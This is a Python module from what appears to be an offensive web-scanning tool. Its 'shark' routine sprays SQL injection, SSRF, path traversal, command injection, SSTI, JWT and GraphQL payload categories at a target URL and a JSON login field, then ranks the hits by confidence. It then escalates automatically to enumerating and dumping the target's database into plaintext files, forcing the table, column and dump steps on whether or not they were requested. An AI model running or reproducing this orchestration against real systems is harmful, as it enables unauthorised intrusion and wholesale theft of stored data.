from __future__ import annotations

import asyncio
import json
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from .db import load_category, list_categories
from .json_probe import ProbeResult, run_json_probe
from .runner import FireResult, Runner
from .evidence import EvidenceStore, HitRecord
from .tophat_dump import run_tophat_dump_model


@dataclass
class Bite:
    mode: str
    category: str
    pid: str
    title: str
    payload: str
    confidence: float
    evidence: str
    param: str


@dataclass
class SharkReport:
    bites: list[Bite] = field(default_factory=list)
    discarded: list[str] = field(default_factory=list)
    dump_ok: bool = False
    plaintext: list[str] = field(default_factory=list)


SQLI_ROTATION = [
    "json_injection_lite",
    "years23_26_sqli",
    "sqli_hint",
    "years23_26_jwt",
    "years23_26_graphql",
]

GENERAL_ROTATION = [
    "ssrf_cloud",
    "years23_26_ssrf",
    "lfi_traversal",
    "years23_26_lfi",
    "cmdi_quote_wrap",
    "years23_26_cmdi",
    "ssti_math",
    "years23_26_ssti",
]


def _fp_confidence(evidence: str, confidence: float) -> float:
    ev = evidence.lower()
    if "error leak" in ev or "sql error" in ev or "xpath" in ev:
        return max(confidence, 0.88)
    if "syntax" in ev or "sql" in ev:
        if "boolean" in ev or "fingerprint" in ev:
            return max(confidence, 0.82)
        if "leak" in ev or "extract" in ev:
            return max(confidence, 0.85)
        return min(confidence, 0.45)  # vague syntax-only → likely FP
    if "boolean" in ev or "fingerprint shift" in ev:
        return max(confidence, 0.88)
    if "timing" in ev or "delay" in ev:
        return max(confidence, 0.78)
    if "canary" in ev:
        return max(confidence, 0.9)
    return confidence


def _probe_to_bite(r: ProbeResult, mode: str, category: str, param: str) -> Bite:
    conf = 0.85 if r.hit and "boolean" in r.evidence else (0.7 if r.hit else 0.0)
    conf = _fp_confidence(r.evidence, conf)
    return Bite(
        mode=mode,
        category=category,
        pid=r.pid,
        title=r.title,
        payload=r.payload,
        confidence=conf,
        evidence=r.evidence,
        param=param,
    )


def _fire_to_bite(r: FireResult, mode: str, category: str, param: str) -> Bite:
    conf = _fp_confidence(r.verdict.evidence, r.verdict.confidence)
    if conf < 0.35 and r.verdict.fired:
        conf = 0.35
    return Bite(
        mode=mode,
        category=category,
        pid=r.pid,
        title=r.title,
        payload="",
        confidence=conf if r.verdict.fired else 0.0,
        evidence=r.verdict.evidence,
        param=param,
    )


def _write_plain(dump_dir: Path, name: str, text: str) -> str:
    dump_dir.mkdir(parents=True, exist_ok=True)
    p = dump_dir / name
    p.write_text(text, encoding="utf-8", errors="replace")
    return str(p)


async def _scan_category(
    runner: Runner,
    category: str,
    *,
    max_n: int,
    param: str,
) -> list[Bite]:
    rows = load_category(category, max_n or 0)
    if not rows:
        return []
    bites: list[Bite] = []
    results = await runner.run_category(category, rows, max_n=max_n or 0)
    for r in results:
        b = _fire_to_bite(r, "http", category, param)
        if b.confidence > 0:
            bites.append(b)
    return bites


def run_shark(
    *,
    url: str,
    proxy: str | None,
    param: str,
    method: str,
    data: dict[str, str],
    headers: dict[str, str],
    timeout: float,
    insecure: bool,
    json_login: bool,
    json_key: str,
    json_template: dict[str, Any] | None,
    sqlmap_dbms: str,
    tables: bool,
    columns: bool,
    dump: bool,
    dump_dir: Path,
    max_per_cat: int,
    verbose: bool,
    console,
) -> SharkReport:
    report = SharkReport()
    lines: list[str] = [f"shark target={url}", f"time={time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}", ""]

    if json_login:
        tmpl = json_template or {"username": "admin", "password": "test"}
        for cat in SQLI_ROTATION:
            if cat not in list_categories():
                continue
            rows = load_category(cat, max_per_cat or 0)
            if not rows:
                continue
            results = run_json_probe(
                url,
                rows,
                field=json_key,
                method=method or "POST",
                headers=headers,
                template=tmpl,
                timeout=timeout,
                insecure=insecure,
                proxy=proxy,
            )
            for r in results:
                b = _probe_to_bite(r, "json", cat, json_key)
                if b.confidence >= 0.4:
                    report.bites.append(b)
                    lines.append(f"BITE json/{cat} {b.pid} conf={b.confidence:.2f} {b.evidence}")
                elif r.hit:
                    report.discarded.append(f"fp json/{cat} {r.pid} {r.evidence}")
                    lines.append(f"PIVOT fp json/{cat} {r.pid} {r.evidence}")
            if any(b.confidence >= 0.85 for b in report.bites if b.category == cat):
                if verbose:
                    console.print(f"[green]shark locks {cat}[/green]")
                break

    runner = Runner(
        url,
        proxy=proxy,
        param=param,
        method=method,
        data=data,
        headers=headers,
        timeout=timeout,
        insecure=insecure,
        rps=3.0,
    )
    rotation = (SQLI_ROTATION + GENERAL_ROTATION) if not json_login else (SQLI_ROTATION + GENERAL_ROTATION)
    for cat in rotation:
        if cat not in list_categories():
            continue
        bites = asyncio.run(_scan_category(runner, cat, max_n=max_per_cat, param=param))
        for b in bites:
            if b.confidence >= 0.72:
                report.bites.append(b)
                lines.append(f"BITE http/{cat} {b.pid} conf={b.confidence:.2f} {b.evidence}")
            elif b.confidence >= 0.4:
                report.discarded.append(f"weak {cat} {b.pid} {b.evidence}")
                lines.append(f"NIBBLE weak {cat} {b.pid} conf={b.confidence:.2f}")

    report.bites.sort(key=lambda x: x.confidence, reverse=True)
    best = report.bites[0] if report.bites and report.bites[0].confidence >= 0.72 else None

    if not best:
        for b in report.bites:
            if b.confidence >= 0.5 or (b.confidence >= 0.4 and "sqli" in b.category):
                best = b
                lines.append(f"SHARK escalates leader {b.category} conf={b.confidence:.2f}")
                break

    store = EvidenceStore(dump_dir, tool="Tophat")
    store.set_target(url)
    _write_plain(dump_dir, "shark_probe_log.txt", "\n".join(lines) + "\n")

    for b in report.bites[:25]:
        store.record_hit(
            HitRecord(
                pid=b.pid,
                title=b.title,
                category=b.category,
                url=url,
                status=0,
                elapsed_ms=0.0,
                confidence=b.confidence,
                evidence=b.evidence,
                payload=b.payload,
                mode=b.mode,
            )
        )

    if best and (tables or columns or dump or best.category in SQLI_ROTATION):
        do_tables, do_cols, do_dump = tables or True, columns or True, dump or True
        if "sqli" in best.category or best.category in SQLI_ROTATION:
            _write_plain(dump_dir, "shark_probe_log.txt", "\n".join(lines) + "\n")
        dump = run_tophat_dump_model(
            url,
            param=best.param,
            dbms_hint=sqlmap_dbms,
            proxy=proxy,
            method="POST" if best.mode == "json" else method,
            data=data,
            headers=headers,
            json_template=(json_template or {"username": "admin", "password": "test"}) if best.mode == "json" else None,
            store=store,
            dump_dir=dump_dir,
            skip_beustq=False,
            skip_extract=False,
            do_tables=do_tables,
            do_columns=do_cols,
            do_dump=do_dump,
        )
        report.dump_ok = dump.ok
        report.plaintext.extend(dump.plaintext_paths)
        summary = [
            f"best={best.category} {best.pid} conf={best.confidence:.2f}",
            f"param={best.param} mode={best.mode}",
            f"dump_ok={dump.ok} phases={len(dump.phases)}",
        ]
        for p in dump.phases:
            summary.append(f"  phase {p.phase} ok={p.ok} {p.detail}")
        _write_plain(dump_dir, "shark_summary.txt", "\n".join(summary) + "\n")
        report.plaintext.append(str(dump_dir / "shark_summary.txt"))

    if verbose and console:
        for b in report.bites[:8]:
            console.print(f"shark {b.mode}/{b.category} {b.pid} conf={b.confidence:.2f} {b.evidence}")
        console.print(f"shark plaintext → {dump_dir}")

    return report